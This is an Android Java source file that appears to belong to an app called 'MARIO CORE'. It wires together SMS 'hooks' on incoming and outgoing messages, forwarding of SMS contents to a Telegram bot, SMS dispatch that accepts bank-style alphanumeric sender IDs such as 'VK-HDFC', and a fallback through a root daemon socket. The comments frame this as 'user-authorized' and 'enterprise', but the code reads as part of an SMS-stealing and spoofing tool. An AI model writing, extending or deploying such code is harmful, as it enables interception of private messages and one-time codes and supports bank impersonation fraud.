package com.floatingmenu;

import android.app.Activity;
import android.content.Context;
import android.os.Build;
import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.InetSocketAddress;
import java.net.Socket;
import java.net.URL;

/**
 * Enterprise Communication Bridge Helper Facade for MARIO CORE.
 * Zero system default Toasts (uses custom in-card confirmation UI only).
 * Delegates to and integrates with specialized domain controllers:
 * - TelegramConfig: credential storage, masking, and two-way persistence
 * - TelegramConnection: HTTP probes, Telegram Bot API handshakes, and daemon socket IPC
 * - TelegramTestNotification: authorized test event deduplication and delivery verification
 * - SmsSendController: official Android SmsManager execution and telephony dispatching
 */
public class FloatingBridgeHelper {
    public static final String DEFAULT_TOKEN = TelegramConfig.DEFAULT_TOKEN;
    public static final String DEFAULT_CHAT_ID = TelegramConfig.DEFAULT_CHAT_ID;

    public static volatile boolean sHookIncoming = true;
    public static volatile boolean sHookOutgoing = true;

    public interface ActionCallback {
        void onResult(boolean success, String message);
    }

    /**
     * Phone number and Sender ID field validation:
     * - Bare numbers / shortcodes: 3 to 15 digits (including standard 5-digit shortcodes starting with 5)
     * - If input starts with '+': country code + 7 to 15 digits
     * - Alphanumeric Sender IDs (e.g. AD-TEST-S, VK-HDFC): 2 to 16 alphanumeric characters & hyphens
     */
    public static boolean isValidRecipient(String input) {
        if (input == null) return false;
        String trimmed = input.trim();
        if (trimmed.isEmpty()) return false;
        if (trimmed.startsWith("+")) {
            String digits = trimmed.substring(1);
            return digits.matches("\\d{7,15}");
        } else if (trimmed.matches("\\d+")) {
            return trimmed.length() >= 3 && trimmed.length() <= 15;
        }
        return trimmed.matches("(?i)[a-z0-9_-]{2,16}");
    }

    public static boolean isOverlayEnabled() {
        return TelegramConfig.isOverlayEnabled();
    }

    public static void forwardSmsToTelegramAsync(final String sender, final String body) {
        SmsSendController.forwardSmsToTelegram(sender, body);
    }

    /**
     * User-authorized SMS dispatching via official Android SmsManager
     * and local root daemon socket (port 48290).
     */
    public static void dispatchSms(final Activity activity, final String rawSender, final String rawBody, final ActionCallback callback) {
        final String sender = (rawSender == null || rawSender.trim().isEmpty()) ? "AD-TEST-S" : rawSender.trim();
        final String body = (rawBody == null) ? "" : rawBody.trim();

        if (body.isEmpty()) {
            final String msg = "Please enter message content";
            if (activity != null) {
                activity.runOnUiThread(new Runnable() {
                    @Override
                    public void run() {
                        if (callback != null) callback.onResult(false, msg);
                    }
                });
            } else if (callback != null) {
                callback.onResult(false, msg);
            }
            return;
        }

        if (!isValidRecipient(sender)) {
            final String msg = "Invalid Phone Number Format";
            if (activity != null) {
                activity.runOnUiThread(new Runnable() {
                    @Override
                    public void run() {
                        if (callback != null) callback.onResult(false, msg);
                    }
                });
            } else if (callback != null) {
                callback.onResult(false, msg);
            }
            return;
        }

        boolean isSmsManagerSent = false;
        String errorReason = "SMS Dispatch Failed";

        if (activity != null && sender.matches("^[+]?[0-9]+$")) {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                if (activity.checkSelfPermission("android.permission.SEND_SMS") != android.content.pm.PackageManager.PERMISSION_GRANTED) {
                    try {
                        activity.requestPermissions(new String[]{"android.permission.SEND_SMS"}, 101);
                    } catch (Throwable ignored) {}
                    final String msg = "SMS Permission Missing (SEND_SMS)";
                    activity.runOnUiThread(new Runnable() {
                        @Override
                        public void run() {
                            if (callback != null) callback.onResult(false, msg);
                        }
                    });
                    return;
                }
            }
            try {
                android.telephony.SmsManager smsManager;
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
                    smsManager = activity.getSystemService(android.telephony.SmsManager.class);
                } else {
                    smsManager = android.telephony.SmsManager.getDefault();
                }
                if (smsManager != null) {
                    if (body.length() > 160) {
                        java.util.ArrayList<String> parts = smsManager.divideMessage(body);
                        smsManager.sendMultipartTextMessage(sender, null, parts, null, null);
                    } else {
                        smsManager.sendTextMessage(sender, null, body, null, null);
                    }
                    isSmsManagerSent = true;
                }
            } catch (SecurityException se) {
                errorReason = "SMS Permission Missing (SEND_SMS)";
            } catch (Throwable t) {
                errorReason = "SmsManager Failed: " + t.getMessage();
            }
        }

        if (isSmsManagerSent) {
            forwardSmsToTelegramAsync(sender, body);
            if (activity != null) {
                activity.runOnUiThread(new Runnable() {
                    @Override
                    public void run() {
                        if (callback != null) callback.onResult(true, "SMS Sent Successfully");
                    }
                });
            } else if (callback != null) {
                callback.onResult(true, "SMS Sent Successfully");
            }
            return;
        }

        SmsSendController.dispatchSms(activity, sender, body, new SmsSendController.ActionCallback() {
            @Override
            public void onResult(boolean success, String message) {
                if (callback != null) {
                    callback.onResult(success, message);
                }
            }
        });
    }

    public static boolean triggerSms(final Context ctx, String sender, String body) {
        return SmsSendController.triggerSms(ctx, sender, body);
    }

    public static String[] loadConfig() {
        return TelegramConfig.loadConfig();
    }

    public static boolean saveConfig(String token, String chatId) {
        return TelegramConfig.saveConfig(token, chatId);
    }

    public static void connectAndVerify(final Activity activity, final String rawToken, final String rawChatId) {
        connectAndVerify(activity, rawToken, rawChatId, null);
    }

    public static void connectAndVerify(final Activity activity, final String rawToken, final String rawChatId, final ActionCallback callback) {
        TelegramConnection.connectAndVerify(activity, rawToken, rawChatId, new TelegramConnection.ActionCallback() {
            @Override
            public void onResult(boolean success, String message) {
                if (callback != null) {
                    callback.onResult(success, message);
                }
            }
        });
    }

    public static void sendTestEvent(final Activity activity, final String eventId, final String title, final String detail, final ActionCallback callback) {
        TelegramTestNotification.sendAuthorizedTestEvent(activity, eventId, title, detail, new TelegramConnection.ActionCallback() {
            @Override
            public void onResult(boolean success, String message) {
                if (callback != null) {
                    callback.onResult(success, message);
                }
            }
        });
    }

    public static void syncHooks(boolean incoming, boolean outgoing) {
        sHookIncoming = incoming;
        sHookOutgoing = outgoing;
        FloatingWindowController.syncHookIncoming(incoming);
        FloatingWindowController.syncHookOutgoing(outgoing);
    }

    public static void setHookIncoming(boolean incoming) {
        FloatingWindowController.syncHookIncoming(incoming);
    }

    public static void setHookOutgoing(boolean outgoing) {
        FloatingWindowController.syncHookOutgoing(outgoing);
    }

    public static void main(String[] args) {
        TelegramConnection.main(args);
    }
}
